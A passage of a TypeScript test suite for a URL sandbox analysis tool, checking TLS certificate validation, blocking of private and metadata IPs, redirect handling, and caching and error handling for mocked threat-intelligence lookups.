    assert.equal(mod.findings[0].title, 'Valid TLS Certificate Chain Verified');
    assert.ok(
      mod.findings[0].evidence.some((e) => e.value.includes(summary.fingerprint256!)),
      'Expected SHA-256 fingerprint in evidence',
    );

    // SHA-256 fallback derivation from raw DER bytes when fingerprint256 is omitted
    const rawDerStub = Buffer.from('synthetic-der-bytes-for-sha256-check');
    const extractedFromRaw = extractCertificateChain({
      subject: { CN: 'raw.example.org' } as never,
      issuer: { CN: 'Raw CA' } as never,
      raw: rawDerStub,
      valid_from: '2026-01-01T00:00:00Z',
      valid_to: '2027-01-01T00:00:00Z',
    });
    assert.equal(extractedFromRaw.chain.length, 1);
    assert.ok(extractedFromRaw.chain[0].fingerprint256);
    assert.equal(extractedFromRaw.chain[0].fingerprint256?.split(':').length, 32);
  });

  // 32. Validity windows: expired, not-yet-valid, expiring within 14d, newly issued (< 7d)
  await runTest('32. Stage 5C-2: Certificate validity windows (expired, not-yet-valid, expiring <=14d, newly issued <7d)', async () => {
    const target = validateAndNormalizeSandboxUrl('https://portal.example.org/').target!;

    // Case A: Expired certificate -> high
    const expiredMod = await runSslTlsAnalysisModule({
      target,
      pinnedIp: '93.184.216.34',
      policy: LIVE_TEST_POLICY,
      nowMs: FIXED_NOW_MS,
      tlsProbe: async () =>
        makeMockTlsSummary({
          authorized: false,
          authorizationError: 'CERT_HAS_EXPIRED',
          validFrom: '2025-01-01T00:00:00.000Z',
          validTo: '2026-06-01T00:00:00.000Z',
        }),
    });
    assert.equal(expiredMod.metadata?.isExpired, true);
    const expiredFinding = expiredMod.findings.find((f) =>
      f.title.includes('Expired TLS Certificate Observed'),
    );
    assert.ok(expiredFinding);
    assert.equal(expiredFinding.severity, 'high');
    // Must not emit redundant generic untrusted finding for the same failure
    assert.equal(
      expiredMod.findings.some((f) => f.title === 'Untrusted or Invalid TLS Certificate Chain'),
      false,
    );

    // Case B: Not-yet-valid certificate -> high
    const futureMod = await runSslTlsAnalysisModule({
      target,
      pinnedIp: '93.184.216.34',
      policy: LIVE_TEST_POLICY,
      nowMs: FIXED_NOW_MS,
      tlsProbe: async () =>
        makeMockTlsSummary({
          authorized: false,
          authorizationError: 'CERT_NOT_YET_VALID',
          validFrom: '2026-07-01T00:00:00.000Z',
          validTo: '2027-07-01T00:00:00.000Z',
        }),
    });
    assert.equal(futureMod.metadata?.isNotYetValid, true);
    const futureFinding = futureMod.findings.find((f) =>
      f.title.includes('TLS Certificate Is Not Yet Valid'),
    );
    assert.ok(futureFinding);
    assert.equal(futureFinding.severity, 'high');

    // Case C: Expiring within 14 days (5 days remaining) -> low warning
    const expiringMod = await runSslTlsAnalysisModule({
      target,
      pinnedIp: '93.184.216.34',
      policy: LIVE_TEST_POLICY,
      nowMs: FIXED_NOW_MS,
      tlsProbe: async () =>
        makeMockTlsSummary({
          authorized: true,
          validFrom: '2026-03-01T00:00:00.000Z',
          validTo: '2026-06-20T12:00:00.000Z',
        }),
    });
    assert.equal(expiringMod.metadata?.isExpiringSoon, true);
    const expiringFinding = expiringMod.findings.find((f) =>
      f.title.includes('TLS Certificate Expiring Soon'),
    );
    assert.ok(expiringFinding);
    assert.equal(expiringFinding.severity, 'low');

    // Case D: Newly issued (< 7 days old) -> informational ONLY, NEVER malicious alone (score === 0)
    const newlyIssuedMod = await runSslTlsAnalysisModule({
      target,
      pinnedIp: '93.184.216.34',
      policy: LIVE_TEST_POLICY,
      nowMs: FIXED_NOW_MS,
      tlsProbe: async () =>
        makeMockTlsSummary({
          authorized: true,
          validFrom: '2026-06-13T12:00:00.000Z', // 2 days old
          validTo: '2026-09-11T12:00:00.000Z',
        }),
    });
    assert.equal(newlyIssuedMod.metadata?.isNewlyIssued, true);
    const newlyFinding = newlyIssuedMod.findings.find((f) =>
      f.title.includes('Newly Issued TLS Certificate'),
    );
    assert.ok(newlyFinding);
    assert.equal(newlyFinding.severity, 'info');

    const newlyRisk = calculateSandboxRiskAssessment({
      modules: [newlyIssuedMod],
      findings: newlyIssuedMod.findings,
      providerResults: [],
    });
    assert.equal(newlyRisk.score, 0, 'Newly issued valid cert alone must contribute 0 risk points');
    assert.notEqual(newlyRisk.verdict, 'malicious');

    // Unparseable dates degrade honestly without fabrication
    const badDates = evaluateCertificateValidity(null, 'not-a-date', FIXED_NOW_MS);
    assert.equal(badDates.parseable, false);
    assert.equal(badDates.daysUntilExpiry, null);
  });

  // 33. Hostname & SAN validation (exact, valid wildcard, invalid wildcard depth, mismatch)
  await runTest('33. Stage 5C-2: Hostname and SAN validation detects mismatches and honors wildcard rules', async () => {
    assert.equal(
      validateCertificateHostname('app.example.org', null, ['DNS:*.example.org'], false).matched,
      true,
    );
    assert.equal(
      validateCertificateHostname('example.org', null, ['DNS:*.example.org'], false).matched,
      false,
    );
    assert.equal(
      validateCertificateHostname('a.b.example.org', null, ['DNS:*.example.org'], false).matched,
      false,
    );
    assert.equal(
      validateCertificateHostname('93.184.216.34', null, ['IP Address:93.184.216.34'], true)
        .matched,
      true,
    );

    const target = validateAndNormalizeSandboxUrl('https://billing.example.org/pay').target!;
    const mismatchMod = await runSslTlsAnalysisModule({
      target,
      pinnedIp: '93.184.216.34',
      policy: LIVE_TEST_POLICY,
      nowMs: FIXED_NOW_MS,
      tlsProbe: async () =>
        makeMockTlsSummary({
          authorized: false,
          authorizationError: 'ERR_TLS_CERT_ALTNAME_INVALID',
          subjectCN: 'other-domain.example.net',
          subjectAltNames: ['DNS:other-domain.example.net', 'DNS:www.other-domain.example.net'],
        }),
    });

    assert.equal(mismatchMod.metadata?.hostnameMatched, false);
    const mismatchFinding = mismatchMod.findings.find((f) =>
      f.title.includes('TLS Certificate Hostname / SAN Mismatch'),
    );
    assert.ok(mismatchFinding);
    assert.equal(mismatchFinding.severity, 'high');
  });

  // 34. Self-signed and incomplete certificate-chain detection
  await runTest('34. Stage 5C-2: Self-signed and incomplete certificate chains (incomplete chain never auto-malicious)', async () => {
    const target = validateAndNormalizeSandboxUrl('https://portal.example.org/').target!;

    // Case A: Self-signed leaf
    const selfSignedMod = await runSslTlsAnalysisModule({
      target,
      pinnedIp: '93.184.216.34',
      policy: LIVE_TEST_POLICY,
      nowMs: FIXED_NOW_MS,
      tlsProbe: async () =>
        makeMockTlsSummary({
          authorized: false,
          authorizationError: 'DEPTH_ZERO_SELF_SIGNED_CERT',
          subjectCN: 'portal.example.org',
          issuerCN: 'portal.example.org',
          selfSigned: true,
          chain: [
            {
              depth: 0,
              subjectCN: 'portal.example.org',
              subjectO: 'Self',
              issuerCN: 'portal.example.org',
              issuerO: 'Self',
              validFrom: '2026-03-01T00:00:00.000Z',
              validTo: '2026-12-01T00:00:00.000Z',
              fingerprint256: 'AA:BB:CC:DD',
              serialNumber: '01',
              keyType: 'RSA',
              keySizeBits: 2048,
              ecCurve: null,
              isSelfSigned: true,
              isCa: true,
            },
          ],
        }),
    });
    assert.equal(selfSignedMod.metadata?.selfSigned, true);
    const selfFinding = selfSignedMod.findings.find((f) =>
      f.title.includes('Self-Signed TLS Certificate Observed'),
    );
    assert.ok(selfFinding);
    assert.equal(selfFinding.severity, 'high');

    // Case B: Incomplete chain (missing intermediate CA) -> medium, NEVER malicious alone
    const incompleteMod = await runSslTlsAnalysisModule({
      target,
      pinnedIp: '93.184.216.34',
      policy: LIVE_TEST_POLICY,
      nowMs: FIXED_NOW_MS,
      tlsProbe: async () =>
        makeMockTlsSummary({
          authorized: false,
          authorizationError: 'UNABLE_TO_VERIFY_LEAF_SIGNATURE',
          selfSigned: false,
          chain: [
            {
              depth: 0,
              subjectCN: 'portal.example.org',
              subjectO: 'Example Org',
              issuerCN: 'Missing Intermediate CA',
              issuerO: 'Example Trust Services',
              validFrom: '2026-03-01T00:00:00.000Z',
              validTo: '2026-12-01T00:00:00.000Z',
              fingerprint256: 'AA:BB:CC:EE',
              serialNumber: '02',
              keyType: 'RSA',
              keySizeBits: 2048,
              ecCurve: null,
              isSelfSigned: false,
              isCa: false,
            },
          ],
        }),
    });
    assert.equal(incompleteMod.metadata?.incompleteChain, true);
    const incompleteFinding = incompleteMod.findings.find((f) =>
      f.title.includes('Incomplete TLS Certificate Chain'),
    );
    assert.ok(incompleteFinding);
    assert.equal(incompleteFinding.severity, 'medium');

    const incompleteRisk = calculateSandboxRiskAssessment({
      modules: [incompleteMod],
      findings: incompleteMod.findings,
      providerResults: [],
    });
    assert.notEqual(
      incompleteRisk.verdict,
      'malicious',
      'Incomplete certificate chain alone must never classify site as malicious',
    );
  });

  // 35. Weak/broken cipher suite, deprecated protocol, and insufficient key size
  await runTest('35. Stage 5C-2: Weak cipher, deprecated TLS protocol, and insufficient RSA/EC key sizes', async () => {
    assert.equal(evaluateTlsProtocolAndCipher('TLSv1.3', 'TLS_AES_256_GCM_SHA384', null).cipherStrength, 'strong');
    assert.equal(evaluateTlsProtocolAndCipher('TLSv1.2', 'RC4-SHA', null).cipherStrength, 'broken');
    assert.equal(evaluateTlsProtocolAndCipher('TLSv1.2', 'DES-CBC3-SHA', null).cipherStrength, 'weak');
    assert.equal(evaluatePublicKeyStrength('RSA', 1024, null).status, 'insufficient');
    assert.equal(evaluatePublicKeyStrength('RSA', 2048, null).status, 'strong');
    assert.equal(evaluatePublicKeyStrength('EC', 192, 'prime192v1').status, 'insufficient');
    assert.equal(evaluatePublicKeyStrength('EC', 256, 'prime256v1').status, 'strong');

    const target = validateAndNormalizeSandboxUrl('https://legacy.example.org/').target!;
    const weakMod = await runSslTlsAnalysisModule({
      target,
      pinnedIp: '93.184.216.34',
      policy: LIVE_TEST_POLICY,
      nowMs: FIXED_NOW_MS,
      tlsProbe: async () =>
        makeMockTlsSummary({
          subjectCN: 'legacy.example.org',
          subjectAltNames: ['DNS:legacy.example.org'],
          protocol: 'TLSv1.0',
          cipherName: 'DES-CBC3-SHA',
          cipherStandardName: 'TLS_RSA_WITH_3DES_EDE_CBC_SHA',
          keyType: 'RSA',
          keySizeBits: 1024,
        }),
    });

    assert.equal(weakMod.metadata?.cipherStrength, 'weak');
    assert.ok(
      weakMod.findings.some(
        (f) => f.title.includes('Deprecated TLS Protocol Negotiated') && f.severity === 'medium',
      ),
    );
    assert.ok(
      weakMod.findings.some(
        (f) => f.title.includes('Weak TLS Cipher Suite Negotiated') && f.severity === 'medium',
      ),
    );
    assert.ok(
      weakMod.findings.some(
        (f) => f.title.includes('Insufficient TLS Public Key Strength') && f.severity === 'high',
      ),
    );
  });

  // 36. Certificate-chain cycle detection and strict maximum depth protection
  await runTest('36. Stage 5C-2: Certificate-chain cycle detection and max chain depth protection', async () => {
    // Normal self-terminating root CA (root.issuerCertificate === root) is NOT a cycle
    const rootCert: Record<string, unknown> = {
      subject: { CN: 'Trusted Root CA' },
      issuer: { CN: 'Trusted Root CA' },
      fingerprint256: 'AA:00:00:01',
      valid_from: '2020-01-01T00:00:00Z',
      valid_to: '2035-01-01T00:00:00Z',
    };
    rootCert.issuerCertificate = rootCert;
    const leafNormal: Record<string, unknown> = {
      subject: { CN: 'ok.example.org' },
      issuer: { CN: 'Trusted Root CA' },
      fingerprint256: 'AA:00:00:02',
      valid_from: '2026-01-01T00:00:00Z',
      valid_to: '2027-01-01T00:00:00Z',
      issuerCertificate: rootCert,
    };
    const normalChain = extractCertificateChain(leafNormal as never);
    assert.equal(normalChain.chain.length, 2);
    assert.equal(normalChain.cycleDetected, false);
    assert.equal(normalChain.depthLimitExceeded, false);
    assert.equal(normalChain.chain[1].isSelfSigned, true);

    // Multi-node cycle: leaf -> interA -> leaf
    const cycleLeaf: Record<string, unknown> = {
      subject: { CN: 'cycle.example.org' },
      issuer: { CN: 'Cycle CA' },
      fingerprint256: 'CC:00:00:01',
      valid_from: '2026-01-01T00:00:00Z',
      valid_to: '2027-01-01T00:00:00Z',
    };
    const cycleInter: Record<string, unknown> = {
      subject: { CN: 'Cycle CA' },
      issuer: { CN: 'cycle.example.org' },
      fingerprint256: 'CC:00:00:02',
      valid_from: '2026-01-01T00:00:00Z',
      valid_to: '2027-01-01T00:00:00Z',
      issuerCertificate: cycleLeaf,
    };
    cycleLeaf.issuerCertificate = cycleInter;

    const cycleChain = extractCertificateChain(cycleLeaf as never);
    assert.equal(cycleChain.cycleDetected, true);
    assert.equal(cycleChain.chain.length, 2);

    // Excessive chain depth (> MAX_CERT_CHAIN_DEPTH = 8)
    let deepNode: Record<string, unknown> | undefined;
    for (let i = 11; i >= 0; i -= 1) {
      deepNode = {
        subject: { CN: `Cert-${i}` },
        issuer: { CN: `Cert-${i + 1}` },
        fingerprint256: `DD:00:00:${i.toString(16).padStart(2, '0').toUpperCase()}`,
        valid_from: '2026-01-01T00:00:00Z',
        valid_to: '2027-01-01T00:00:00Z',
        issuerCertificate: deepNode,
      };
    }
    const deepChain = extractCertificateChain(deepNode as never);
    assert.equal(deepChain.depthLimitExceeded, true);
    assert.equal(deepChain.chain.length, MAX_CERT_CHAIN_DEPTH);
    assert.equal(deepChain.cycleDetected, false);

    // Module reports cycle and depth limit cleanly
    const target = validateAndNormalizeSandboxUrl('https://portal.example.org/').target!;
    const cycleMod = await runSslTlsAnalysisModule({
      target,
      pinnedIp: '93.184.216.34',
      policy: LIVE_TEST_POLICY,
      nowMs: FIXED_NOW_MS,
      tlsProbe: async () =>
        makeMockTlsSummary({
          cycleDetected: true,
          depthLimitExceeded: true,
        }),
    });
    assert.equal(cycleMod.metadata?.cycleDetected, true);
    assert.equal(cycleMod.metadata?.depthLimitExceeded, true);
    assert.ok(cycleMod.findings.some((f) => f.title.includes('Cycle Detected')));
    assert.ok(cycleMod.findings.some((f) => f.title.includes('Exceeded Maximum Depth')));
  });

  // 37. Unavailable TLS inspection, SSRF IP block, and connection errors (distinct from cert failures)
  await runTest('37. Stage 5C-2: Unavailable TLS, blocked private IPs, and connection errors cleanly distinguished', async () => {
    // Plaintext HTTP -> unavailable
    const httpTarget = validateAndNormalizeSandboxUrl('http://plain.example.org/').target!;
    const httpMod = await runSslTlsAnalysisModule({
      target: httpTarget,
      pinnedIp: '93.184.216.34',
      policy: LIVE_TEST_POLICY,
    });
    assert.equal(httpMod.status, 'unavailable');
    assert.equal(httpMod.metadata?.certificateInspected, false);
    assert.equal(httpMod.findings.length, 0);

    // Live inspection disabled -> unavailable
    const httpsTarget = validateAndNormalizeSandboxUrl('https://portal.example.org/').target!;
    const disabledMod = await runSslTlsAnalysisModule({
      target: httpsTarget,
      pinnedIp: '93.184.216.34',
      policy: { ...LIVE_TEST_POLICY, liveInspectionEnabled: false },
    });
    assert.equal(disabledMod.status, 'unavailable');
    assert.equal(disabledMod.metadata?.certificateInspected, false);

    // Blocked private/metadata IP -> status blocked, probe never invoked
    let probeCalled = false;
    const blockedMod = await runSslTlsAnalysisModule({
      target: httpsTarget,
      pinnedIp: '169.254.169.254',
      policy: LIVE_TEST_POLICY,
      tlsProbe: async () => {
        probeCalled = true;
        return makeMockTlsSummary();
      },
    });
    assert.equal(blockedMod.status, 'blocked');
    assert.equal(probeCalled, false);

    // Direct defaultTlsProbe call against private IP throws before socket connect
    let directBlockErr = '';
    try {
      await defaultTlsProbe({
        pinnedIp: '127.0.0.1',
        port: 443,
        servername: 'example.org',
        timeoutMs: 1000,
      });
    } catch (err) {
      directBlockErr = err instanceof Error ? err.message : String(err);
    }
    assert.ok(directBlockErr.includes('Loopback') || directBlockErr.includes('blocked'));

    // Connection / timeout error -> status 'error', NOT a verified certificate failure
    const errMod = await runSslTlsAnalysisModule({
      target: httpsTarget,
      pinnedIp: '93.184.216.34',
      policy: LIVE_TEST_POLICY,
      tlsProbe: async () => {
        throw new Error('connect ECONNREFUSED 93.184.216.34:443');
      },
    });
    assert.equal(errMod.status, 'error');
    assert.equal(errMod.metadata?.certificateInspected, false);
    assert.equal(errMod.findings.length, 0);
    assert.ok(errMod.limitations.some((l) => l.includes('distinct from a verified certificate rejection')));
  });

  // 38. Orchestrator aligns TLS target host & pinned IP on HTTP->HTTPS redirect
  await runTest('38. Stage 5C-2: Orchestrator inspects final HTTPS host and pinned IP after HTTP->HTTPS redirect', async () => {
    const now = new Date().toISOString();
    const initialTarget = validateAndNormalizeSandboxUrl('http://start.example.org/').target!;
    let inspectedServername = '';
    let inspectedPinnedIp = '';

    const dnsLookup: DnsLookupFn = async (host) =>
      host === 'secure-final.example.org'
        ? [{ address: '93.184.216.99', family: 4 }]
        : [{ address: '93.184.216.34', family: 4 }];

    const transport: SafeHttpTransportFn = async (params) => {
      if (params.url.href === 'http://start.example.org/') {
        const headers: Record<string, string> = { location: 'https://secure-final.example.org/' };
        return {
          statusCode: 301,
          headers,
          bodyText: '',
          bytesRead: 0,
          contentType: 'text/plain',
          binarySkipped: false,
        };
      }
      const headers: Record<string, string> = { 'content-type': 'text/html' };
      return {
        statusCode: 200,
        headers,
        bodyText: '<html><head><title>Secure</title></head><body>OK</body></html>',
        bytesRead: 61,
        contentType: 'text/html',
        binarySkipped: false,
      };
    };

    const tlsProbe: TlsProbeFn = async (params) => {
      inspectedServername = params.servername;
      inspectedPinnedIp = params.pinnedIp;
      return makeMockTlsSummary({
        subjectCN: 'secure-final.example.org',
        subjectAltNames: ['DNS:secure-final.example.org'],
      });
    };

    const inv = await executeSandboxInvestigation({
      investigation: {
        id: 'SBX-INV-TLS-REDIRECT',
        target: initialTarget,
        status: 'queued',
        verdict: 'pending',
        createdAt: now,
        updatedAt: now,
        completedAt: null,
        createdByAnalystId: 'ANL-1',
        createdByAnalystName: 'Test Analyst',
        origin: 'LOCAL_TELEMETRY',
        isSimulated: false,
        inspectionMode: 'controlled_live',
        modules: [],
        findings: [],
        evidence: [],
        providerResults: [],
        riskAssessment: null,
        aiAnalysis: null,
        report: null,
        linkedIncidentId: null,
        linkedEventIds: [],
        linkedIndicatorIds: [],
        notes: [],
      },
      internalIndicators: [],
      internalEvents: [],
      internalDetections: [],
      internalIncidents: [],
      providerRegistry: new ExternalThreatIntelRegistry(),
      allowExternalProviders: false,
      allowAiAnalysis: false,
      policy: LIVE_TEST_POLICY,
      dnsLookup,
      transport,
      tlsProbe,
    });

    assert.equal(inspectedServername, 'secure-final.example.org');
    assert.equal(inspectedPinnedIp, '93.184.216.99');
    const sslMod = inv.modules.find((m) => m.moduleId === 'ssl_tls_analysis');
    assert.ok(sslMod);
    assert.equal(sslMod.status, 'completed');
    assert.equal(sslMod.metadata?.inspectedHost, 'secure-final.example.org');
  });

  // =========================================================================
  // Stage 5C-3: Threat Intelligence Reliability & Caching Verification Suite
  // =========================================================================

  const jsonResponse = (body: unknown, status = 200): Response =>
    new Response(JSON.stringify(body), {
      status,
      headers: { 'Content-Type': 'application/json' },
    });

  // 39. Provider caching hits across all 4 providers, provenance/metadata preservation, & TTL expiry
  await runTest('39. Stage 5C-3: Provider cache hits, metadata/provenance preservation, and TTL expiration (all 4 providers)', async () => {
    assert.ok(
      DEFAULT_PROVIDER_CACHE_TTL_MS >= 5 * 60 * 1000 &&
        DEFAULT_PROVIDER_CACHE_TTL_MS <= 10 * 60 * 1000,
      'Default provider cache TTL must be between 5 and 10 minutes',
    );

    let clockMs = Date.parse('2026-06-15T12:00:00.000Z');
    const fetchCounts: Record<string, number> = {
      virustotal: 0,
      abuseipdb: 0,
      urlhaus: 0,
      alienvault_otx: 0,
    };

    const mockFetch: ProviderFetchFn = async (input) => {
      const url = String(input);
      if (url.includes('virustotal.com')) {
        fetchCounts.virustotal += 1;
        return jsonResponse({
          data: {
            attributes: {
              last_analysis_stats: { malicious: 4, suspicious: 1, harmless: 60, undetected: 5 },
            },
          },
        });
      }
      if (url.includes('abuseipdb.com')) {
        fetchCounts.abuseipdb += 1;
        return jsonResponse({
          data: { abuseConfidenceScore: 82, totalReports: 19, isp: 'Example Bulletproof Host' },
        });
      }
      if (url.includes('urlhaus-api.abuse.ch')) {
        fetchCounts.urlhaus += 1;
        return jsonResponse({
          query_status: 'ok',
          threat: 'malware_download',
          url_status: 'online',
        });
      }
      if (url.includes('otx.alienvault.com')) {
        fetchCounts.alienvault_otx += 1;
        return jsonResponse({ pulse_info: { count: 4 } });
      }
      return jsonResponse({}, 404);
    };

    const registry = new ExternalThreatIntelRegistry({
      cacheTtlMs: 6 * 60 * 1000, // 6 minutes
      nowFn: () => clockMs,
      fetchFn: mockFetch,
      apiKeyOverrides: {
        virustotal: 'test-vt-key',
        abuseipdb: 'test-abuse-key',
        urlhaus: 'test-urlhaus-key',
        alienvault_otx: 'test-otx-key',
      },
    });

    const checks: Array<{
      id: 'virustotal' | 'abuseipdb' | 'urlhaus' | 'alienvault_otx';
      value: string;
      type: 'url' | 'ipv4' | 'domain';
    }> = [
      { id: 'virustotal', value: 'https://cache-hit.example.org/drop', type: 'url' },
      { id: 'abuseipdb', value: '93.184.216.34', type: 'ipv4' },
      { id: 'urlhaus', value: 'https://cache-hit.example.org/drop', type: 'url' },
      { id: 'alienvault_otx', value: 'cache-hit.example.org', type: 'domain' },
    ];

    for (const c of checks) {
      const provider = registry.getProvider(c.id)!;
      const first = await provider.lookupIndicator(c.value, c.type);
      assert.equal(first.available, true);
      assert.equal(first.origin, 'EXTERNAL_THREAT_INTEL');
      assert.equal(first.isSimulated, false);
      assert.equal(first.reputation, 'malicious');
      assert.equal(first.metadata?.cacheHit, false);

      // Immediate second call (even within cooldown!) returns cached result with preserved provenance & retrievedAt
      clockMs += 500;
      const second = await provider.lookupIndicator(c.value, c.type);
      assert.equal(second.available, true);
      assert.equal(second.origin, 'EXTERNAL_THREAT_INTEL');
      assert.equal(second.providerId, c.id);
      assert.equal(second.reputation, first.reputation);
      assert.equal(second.reputationScore, first.reputationScore);
      assert.equal(second.retrievedAt, first.retrievedAt);
      assert.equal(second.metadata?.cacheHit, true);
      assert.equal(fetchCounts[c.id], 1, `Expected single upstream call for ${c.id}`);
    }

    // Advance clock past 6-minute TTL -> entries expire and trigger fresh upstream lookup
    clockMs += 6 * 60 * 1000 + 1000;
    for (const c of checks) {
      const provider = registry.getProvider(c.id)!;
      const refreshed = await provider.lookupIndicator(c.value, c.type);
      assert.equal(refreshed.available, true);
      assert.equal(refreshed.metadata?.cacheHit, false);
      assert.equal(fetchCounts[c.id], 2, `Expected refreshed upstream call after TTL for ${c.id}`);
    }
  });

  // 40. Single-flight deduplication for concurrent identical requests
  await runTest('40. Stage 5C-3: Concurrent identical provider requests coalesce into one upstream call', async () => {
    let clockMs = Date.parse('2026-06-15T12:00:00.000Z');
    let upstreamCalls = 0;
    let releaseUpstream!: () => void;
    const upstreamGate = new Promise<void>((resolve) => {
      releaseUpstream = resolve;
    });

    const registry = new ExternalThreatIntelRegistry({
      cacheTtlMs: 5 * 60 * 1000,
      nowFn: () => clockMs,
      apiKeyOverrides: { virustotal: 'test-vt-key' },
      fetchFn: async () => {
        upstreamCalls += 1;
        await upstreamGate;
        return jsonResponse({
          data: {
            attributes: {
              last_analysis_stats: { malicious: 0, suspicious: 2, harmless: 50, undetected: 10 },
            },
          },
        });
      },
    });

    const vt = registry.getProvider('virustotal')!;
    const p1 = vt.lookupIndicator('https://CONCURRENT.Example.Org:443/Login', 'url');
    const p2 = vt.lookupIndicator('https://concurrent.example.org/Login', 'url');
    const p3 = vt.lookupIndicator('https://concurrent.example.org/Login#frag', 'url');

    releaseUpstream();
    const [r1, r2, r3] = await Promise.all([p1, p2, p3]);

    assert.equal(upstreamCalls, 1, '3 concurrent normalized-identical requests must trigger only 1 fetch');
    assert.equal(r1.available, true);
    assert.equal(r2.available, true);
    assert.equal(r3.available, true);
    assert.equal(r1.reputation, 'suspicious');
    assert.equal(r2.reputation, 'suspicious');
    assert.equal(r3.reputation, 'suspicious');
    assert.equal(r2.metadata?.coalescedInFlight, true);
    assert.equal(r3.metadata?.coalescedInFlight, true);
    assert.equal(r2.retrievedAt, r1.retrievedAt);
  });

  // 41. Cache key normalization & isolation across providers and indicator types
  await runTest('41. Stage 5C-3: Cache key normalization and strict isolation across providers and indicator types', async () => {
    // Normalization rules
    assert.equal(normalizeIndicatorValue('domain', '  EXAMPLE.ORG. '), 'example.org');
    assert.equal(
      normalizeIndicatorValue('url', 'HTTPS://Example.ORG:443/CasePath?a=1#frag'),
      'https://example.org/CasePath?a=1',
    );
    assert.notEqual(
      normalizeIndicatorValue('url', 'https://example.org/CasePath'),
      normalizeIndicatorValue('url', 'https://example.org/casepath'),
      'URL paths remain case-sensitive',
    );
    assert.equal(normalizeIndicatorValue('ipv6', '[2001:4860:4860::8888]'), '2001:4860:4860::8888');

    // Distinct cache keys across providers and indicator types
    assert.notEqual(
      buildProviderCacheKey('virustotal', 'domain', 'example.org'),
      buildProviderCacheKey('alienvault_otx', 'domain', 'example.org'),
    );
    assert.notEqual(
      buildProviderCacheKey('virustotal', 'domain', 'example.org'),
      buildProviderCacheKey('virustotal', 'url', 'https://example.org/'),
    );
    assert.notEqual(
      buildProviderCacheKey('virustotal', 'ipv4', '93.184.216.34'),
      buildProviderCacheKey('virustotal', 'domain', '93.184.216.34'),
    );

    // Runtime isolation test: same indicator string on different providers & types never cross-contaminates
    let clockMs = Date.parse('2026-06-15T12:00:00.000Z');
    const registry = new ExternalThreatIntelRegistry({
      cacheTtlMs: 5 * 60 * 1000,
      nowFn: () => clockMs,
      minIntervalOverrides: { virustotal: 0, urlhaus: 0, alienvault_otx: 0 },
      apiKeyOverrides: {
        virustotal: 'test-vt',
        urlhaus: 'test-uh',
        alienvault_otx: 'test-otx',
      },
      fetchFn: async (input) => {
        const url = String(input);
        if (url.includes('virustotal.com/api/v3/domains/')) {
          return jsonResponse({
            data: { attributes: { last_analysis_stats: { malicious: 5, harmless: 40 } } },
          });
        }
        if (url.includes('virustotal.com/api/v3/urls/')) {
          return jsonResponse({
            data: { attributes: { last_analysis_stats: { malicious: 0, harmless: 60 } } },
          });
        }
        if (url.includes('otx.alienvault.com')) {
          return jsonResponse({ pulse_info: { count: 0 } });
        }
        return jsonResponse({ query_status: 'no_results' });
      },
    });

    const vt = registry.getProvider('virustotal')!;
    const otx = registry.getProvider('alienvault_otx')!;

    const vtDomain = await vt.lookupIndicator('SHARED.EXAMPLE.ORG.', 'domain');
    const vtDomainCached = await vt.lookupIndicator('shared.example.org', 'domain');
    const vtUrl = await vt.lookupIndicator('https://shared.example.org/', 'url');
    const otxDomain = await otx.lookupIndicator('shared.example.org', 'domain');

    assert.equal(vtDomain.reputation, 'malicious');
    assert.equal(vtDomainCached.metadata?.cacheHit, true);
    assert.equal(vtDomainCached.reputation, 'malicious');
    assert.equal(vtUrl.reputation, 'clean', 'URL lookup must not return cached domain verdict');
    assert.equal(vtUrl.metadata?.cacheHit, false);
    assert.equal(otxDomain.reputation, 'unknown', 'OTX lookup must not return cached VT verdict');
    assert.equal(otxDomain.metadata?.cacheHit, false);
  });

  // 42. Transient errors, auth failures (401/403), rate limits, NOT_CONFIGURED, UNSUPPORTED_TYPE are never cached
  await runTest('42. Stage 5C-3: Transient network/5xx errors, auth failures (401/403), and NOT_CONFIGURED are never cached', async () => {
    let clockMs = Date.parse('2026-06-15T12:00:00.000Z');
    let attempt = 0;

    const registry = new ExternalThreatIntelRegistry({
      cacheTtlMs: 5 * 60 * 1000,
      nowFn: () => clockMs,
      minIntervalOverrides: { virustotal: 0, abuseipdb: 0, urlhaus: 0, alienvault_otx: 0 },
      apiKeyOverrides: {
        virustotal: 'test-vt-key',
        abuseipdb: null, // Explicitly NOT_CONFIGURED
        urlhaus: 'bad-uh-key',
      },
      fetchFn: async (input) => {
        const url = String(input);
        if (url.includes('urlhaus-api.abuse.ch')) {
          return jsonResponse({ error: 'unauthorized' }, 401);
        }
        attempt += 1;
        if (attempt === 1) throw new Error('ECONNRESET transient socket failure');
        if (attempt === 2) return jsonResponse({ error: 'service unavailable' }, 503);
        if (attempt === 3) return jsonResponse({ error: 'forbidden' }, 403);
        if (attempt === 4) return jsonResponse({ error: 'too many requests' }, 429);
        return jsonResponse({
          data: { attributes: { last_analysis_stats: { malicious: 0, harmless: 55 } } },
        });
      },
    });

    const vt = registry.getProvider('virustotal')!;
    const abuse = registry.getProvider('abuseipdb')!;
    const uh = registry.getProvider('urlhaus')!;

    // 1. Network error -> UPSTREAM_ERROR, NOT cached
    const r1 = await vt.lookupIndicator('https://flaky.example.org/', 'url');
    assert.equal(r1.available, false);
    assert.equal(r1.errorCode, 'UPSTREAM_ERROR');
    assert.equal(vt.getCacheSize(), 0);

    // 2. HTTP 503 -> UPSTREAM_ERROR, NOT cached
    const r2 = await vt.lookupIndicator('https://flaky.example.org/', 'url');
    assert.equal(r2.available, false);
    assert.equal(r2.errorCode, 'UPSTREAM_ERROR');
    assert.equal(vt.getCacheSize(), 0);

    // 3. HTTP 403 auth failure -> UPSTREAM_ERROR with authError: true, NOT cached
    const r3 = await vt.lookupIndicator('https://flaky.example.org/', 'url');
    assert.equal(r3.available, false);
    assert.equal(r3.errorCode, 'UPSTREAM_ERROR');
    assert.equal(r3.metadata?.authError, true);
    assert.equal(vt.getCacheSize(), 0);

    // 4. HTTP 429 -> RATE_LIMITED, NOT cached
    const r4 = await vt.lookupIndicator('https://flaky.example.org/', 'url');
    assert.equal(r4.available, false);
    assert.equal(r4.errorCode, 'RATE_LIMITED');
    assert.equal(vt.getCacheSize(), 0);

    // 5. Subsequent recovery succeeds & IS cached
    const r5 = await vt.lookupIndicator('https://flaky.example.org/', 'url');
    assert.equal(r5.available, true);
    assert.equal(r5.reputation, 'clean');
    assert.equal(vt.getCacheSize(), 1);

    // URLhaus HTTP 401 auth error -> NOT cached
    const uh401 = await uh.lookupIndicator('https://flaky.example.org/', 'url');
    assert.equal(uh401.available, false);
    assert.equal(uh401.errorCode, 'UPSTREAM_ERROR');
    assert.equal(uh401.metadata?.authError, true);
    assert.equal(uh.getCacheSize(), 0);

